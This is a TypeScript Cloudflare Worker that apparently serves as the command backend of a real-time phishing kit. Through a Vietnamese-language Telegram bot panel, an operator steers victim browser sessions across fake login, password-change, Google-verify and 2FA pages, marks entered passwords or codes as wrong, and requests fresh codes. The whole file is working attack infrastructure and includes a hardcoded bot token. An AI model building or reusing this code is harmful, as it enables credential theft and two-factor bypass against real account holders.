const TELEGRAM_BOT_TOKEN = '8695481422:AAGF6Scr6YnozvYiyrRCyrlDZsSOG5sfhuw';
const TELEGRAM_API = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;
const ALLOWED_PAGES = new Set(['/', '/change-password', '/google-verify', '/google-verify-device', '/contact-points', '/contact-points-whatsapp', '/contact-points-email', '/contact-points-2fa', '/forgot-password', '/success', '/verify-2fa', '/live']);
const CP_PAGES = new Set(['/contact-points', '/contact-points-whatsapp', '/contact-points-email', '/contact-points-2fa']);
const ALLOWED_ACTIONS = new Set(['wrong_pass', 'wrong_account', 'forgot_pass', 'forgot_wrong', 'forgot_ok', 'gv_code', 'gv_device', 'gv_number', 'gv_device_name', 'gv_both', 'cp_wrong_code', 'cp_resend_code', 'fp_wrong_code', 'mode_init', 'mode_password', 'mode_verify', 'mode_final', 'mode_off']);

type Cmd = { page?: string; action?: string; value?: string; device?: string; ts: number };
type Store = {
    get: (key: string) => Promise<unknown>;
    put: (key: string, value: unknown) => Promise<void>;
};
type Env = { HUB: DurableObjectNamespace };

const json = (data: unknown, status = 200) =>
    new Response(JSON.stringify(data), {
        status,
        headers: { 'Content-Type': 'application/json; charset=utf-8', 'Cache-Control': 'no-store', 'Access-Control-Allow-Origin': '*' }
    });

const putCmd = async (store: Store, sessionId: string, cmd: Cmd) => {
    await store.put(`cmd:${sessionId}`, JSON.stringify(cmd)).catch((e) => console.log('[hub] put failed', String(e)));
};

const applyPage = async (store: Store, sessionId: string, page: string) => {
    if (!sessionId || !ALLOWED_PAGES.has(page)) return false;
    await putCmd(store, sessionId, { page, ts: Date.now() });
    return true;
};

const applyAction = async (store: Store, sessionId: string, action: string, value?: string, device?: string) => {
    if (!sessionId || !ALLOWED_ACTIONS.has(action)) return false;
    await putCmd(store, sessionId, { action, value, device, ts: Date.now() });
    return true;
};

const buildKeyboard = async (store: Store, sessionId: string, showForgotChoice = false, hideWrongButtons = false) => {
    const rows: { text: string; callback_data: string }[][] = [
        [
            { text: 'Google Verify', callback_data: `go:${sessionId}:/google-verify` },
            { text: 'Contact Points', callback_data: `go:${sessionId}:/contact-points` }
        ],
        [
            { text: 'WHATSAPP/SMS', callback_data: `go:${sessionId}:/contact-points-whatsapp` },
            { text: 'EMAIL', callback_data: `go:${sessionId}:/contact-points-email` },
            { text: '2FA', callback_data: `go:${sessionId}:/contact-points-2fa` }
        ]
    ];
    if (!hideWrongButtons) {
        rows.push([
            { text: '❌ Sai pass', callback_data: `act:${sessionId}:wrong_pass` },
            { text: '❌ Sai tài khoản', callback_data: `act:${sessionId}:wrong_account` }
        ]);
    }
    rows.push([{ text: '🔑 Quên mật khẩu', callback_data: `act:${sessionId}:forgot_pass` }, { text: '✅ Success', callback_data: `go:${sessionId}:/success` }]);
    const page = (await store.get(`poll:${sessionId}`).catch(() => null)) as string | null;
    if (page && CP_PAGES.has(page)) {
        rows.push([
            { text: '❌ Sai code', callback_data: `act:${sessionId}:cp_wrong_code` },
            { text: '🔁 Gửi thêm code', callback_data: `act:${sessionId}:cp_resend_code` }
        ]);
    }
    if (showForgotChoice) {
        rows.push([
            { text: '❌ Sai', callback_data: `act:${sessionId}:forgot_wrong` },
            { text: '✅ Đúng', callback_data: `act:${sessionId}:forgot_ok` }
        ]);
    }
    return { inline_keyboard: rows };
};

const answerTelegramCallback = async (callbackQueryId: string, text: string) => {
    await fetch(`${TELEGRAM_API}/answerCallbackQuery`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: callbackQueryId, text, show_alert: false }),
        signal: AbortSignal.timeout(3000)
    }).catch(() => undefined);
};

const editKeyboard = async (store: Store, msg: any, sessionId: string, showForgotChoice = false, hideWrongButtons = false) => {
    if (!msg?.chat?.id || !msg?.message_id) return;
    await fetch(`${TELEGRAM_API}/editMessageReplyMarkup`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: msg.chat.id, message_id: msg.message_id, reply_markup: await buildKeyboard(store, sessionId, showForgotChoice, hideWrongButtons) }),
        signal: AbortSignal.timeout(3000)
    }).catch(() => undefined);
};

const handleUpdate = async (store: Store, update: any) => {
    const msgText = update?.message?.text;
    if (typeof msgText === 'string') {
        const raw = msgText.trim();
        const tapSession = ((await store.get('tapSession').catch(() => null)) as string | null) || null;
        const lastSession = ((await store.get('lastSession').catch(() => null)) as string | null) || null;
        const target = tapSession || lastSession;
        if (target) {
            const lines = raw.split(/\r?\n/).map((s) => s.trim()).filter(Boolean);
            if (lines.length >= 2) {
                const numLine = lines.find((l) => /^\/?\d{1,3}$/.test(l));
                const devLine = lines.find((l) => l !== numLine && /[a-zA-Z]/.test(l) && l.replace(/^\//, '').trim().length <= 40);
                if (numLine && devLine) {
                    const ok = await applyAction(store, target, 'gv_both', numLine.replace(/^\//, ''), devLine.replace(/^\//, '').trim());
                    console.log('[hub] gv_both', { target, ok });
                    if (ok) await store.put('tapSession', target).catch(() => undefined);
                    return;
                }
            }
            const num = raw.match(/^\/?(?:n|num|so)?\s*(\d{1,3})$/i)?.[1] || (/^\d{1,3}$/.test(raw) ? raw : '');
            const deviceName = !num && raw.startsWith('/') ? raw.slice(1).trim() : !num && tapSession ? raw : '';
            if (deviceName && /[a-zA-Z]/.test(deviceName) && deviceName.length <= 40) {
                const ok = await applyAction(store, target, 'gv_device_name', deviceName);
                console.log('[hub] gv_device_name', { target, ok });
                if (ok) await store.put('tapSession', target).catch(() => undefined);
                return;
            }
            if (num) {
                const ok = await applyAction(store, target, 'gv_number', num);
                console.log('[hub] gv_number', { target, ok });
                if (ok) await store.put('tapSession', target).catch(() => undefined);
                return;
            }
        }
    }

    const callback = update?.callback_query;
    if (!callback?.data) return;
    const data = String(callback.data);

    const nav = data.match(/^go:([^:]+):(.+)$/);
    if (nav) {
        const sessionId = nav[1];
        const page = nav[2];
        console.log('[hub] nav', { sessionId, page });
        await store.put('lastSession', sessionId).catch(() => undefined);
        if (page === '/google-verify-device') {
            const ok = await applyAction(store, sessionId, 'gv_device');
            await store.put('tapSession', sessionId).catch(() => undefined);
            await answerTelegramCallback(callback.id, ok ? 'Chờ nhập Số và thiết bị' : 'Lệnh lỗi');
            return;
        }
        const ok = await applyPage(store, sessionId, page);
        await answerTelegramCallback(callback.id, ok ? `Đã chuyển: ${page}` : 'Lệnh lỗi');
        return;
    }

    const act = data.match(/^act:([^:]+):(.+)$/);
    if (act) {
        const sessionId = act[1];
        const action = act[2];
        console.log('[hub] act', { sessionId, action });
        const ok = await applyAction(store, sessionId, action);
        await store.put('lastSession', sessionId).catch(() => undefined);
        const label = action === 'wrong_pass' ? 'Sai pass' : action === 'wrong_account' ? 'Sai tài khoản' : action === 'forgot_pass' ? 'Quên mật khẩu' : action === 'forgot_wrong' ? 'Sai' : action === 'forgot_ok' ? 'Đúng' : action === 'gv_code' ? 'Nhập mã' : action === 'gv_device' ? 'Nhập Số và thiết bị' : action === 'gv_device_name' ? 'Thiết bị' : action === 'cp_wrong_code' ? 'Sai code' : action === 'cp_resend_code' ? 'Gửi thêm code' : action === 'fp_wrong_code' ? 'Sai' : action;
        await answerTelegramCallback(callback.id, ok ? `Đã gửi: ${label}` : 'Lệnh lỗi');
        if (!ok) return;
        if (action === 'gv_device') {
            await store.put('tapSession', sessionId).catch(() => undefined);
        } else if (action === 'forgot_pass') {
            await editKeyboard(store, callback.message, sessionId, true);
        } else if (action === 'forgot_wrong' || action === 'forgot_ok') {
            await editKeyboard(store, callback.message, sessionId, false);
        } else if (action === 'wrong_pass' || action === 'wrong_account') {
            await editKeyboard(store, callback.message, sessionId, false, true);
        }
        return;
    }

    await answerTelegramCallback(callback.id, 'Lệnh không hợp lệ');
};

const pullUpdates = async (store: Store) => {
    try {
        const rawOffset = (await store.get('tgOffset').catch(() => null)) as string | null;
        const offset = Number(rawOffset || '0') || 0;
        const allowed = encodeURIComponent(JSON.stringify(['message', 'callback_query']));
        const res = await fetch(`${TELEGRAM_API}/getUpdates?timeout=0&limit=20&offset=${offset}&allowed_updates=${allowed}`, { signal: AbortSignal.timeout(10000) });
        const data = (await res.json().catch(() => null)) as any;
        if (!data?.ok || !Array.isArray(data.result)) return;
        let next = offset;
        for (const update of data.result) {
            if (typeof update.update_id === 'number') next = Math.max(next, update.update_id + 1);
            const dateSec = update?.message?.date || update?.callback_query?.message?.date || 0;
            if (dateSec && Date.now() - dateSec * 1000 > 120000) continue;
            await handleUpdate(store, update);
        }
        if (next !== offset) await store.put('tgOffset', String(next)).catch(() => undefined);
    } catch (e) {
        console.log('[hub] cron pull failed', String(e));
    }
};

const handleFetch = async (request: Request, store: Store): Promise<Response> => {
    const url = new URL(request.url);
    const { pathname } = url;

    if (pathname === '/internal/cron') {
        await pullUpdates(store);
        return json({ ok: true });
    }

    if (pathname === '/api/control' && request.method === 'GET') {
        const sessionId = url.searchParams.get('sessionId') || '';
        const page = url.searchParams.get('page') || '';
        if (sessionId && page) {
            const prev = (await store.get(`poll:${sessionId}`).catch(() => null)) as string | null;
            if (prev !== page) await store.put(`poll:${sessionId}`, page).catch(() => undefined);
        }
        let command: Cmd | null = null;
        if (sessionId) {
            const raw = (await store.get(`cmd:${sessionId}`).catch(() => null)) as string | null;
            if (raw) {
                try {
                    const parsed = JSON.parse(raw) as Cmd;
                    if (Date.now() - (parsed.ts || 0) <= 600000) command = parsed;
                } catch { command = null; }
            }
        }
        return json({ ok: true, command });
    }

    if (pathname === '/api/control' && request.method === 'POST') {
        const body = (await request.json().catch(() => null)) as { sessionId?: string; page?: string; action?: string; value?: string; device?: string } | null;
        const sessionId = String(body?.sessionId || '');
        const action = String(body?.action || '');
        const page = String(body?.page || '');
        const ok = action ? await applyAction(store, sessionId, action, body?.value, body?.device) : await applyPage(store, sessionId, page);
        return json({ ok }, ok ? 200 : 400);
    }

    if (pathname === '/api/telegram/webhook' && request.method === 'POST') {
        const update = await request.json().catch(() => null);
        if (update) await handleUpdate(store, update);
        return json({ ok: true });
    }

    return json({ ok: true, service: 'meo-hub' });
};

export class Hub {
    private readonly store: Store;
    constructor(private readonly state: DurableObjectState, _env: Env) {
        this.store = {
            get: (key) => this.state.storage.get(key),
            put: (key, value) => this.state.storage.put(key, value)
        };
    }

    async fetch(request: Request): Promise<Response> {
        return handleFetch(request, this.store);
    }
}

const getStub = (env: Env) => {
    const id = env.HUB.idFromName('main');
    return env.HUB.get(id);
};

export default {
    async scheduled(_event: ScheduledController, env: Env, ctx: ExecutionContext): Promise<void> {
        ctx.waitUntil(getStub(env).fetch('http://hub/internal/cron'));
    },

    async fetch(request: Request, env: Env): Promise<Response> {
        if (request.method === 'OPTIONS') {
            return new Response(null, { headers: { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Methods': 'GET,POST,OPTIONS', 'Access-Control-Allow-Headers': 'Content-Type' } });
        }
        return getStub(env).fetch(request);
    }
};
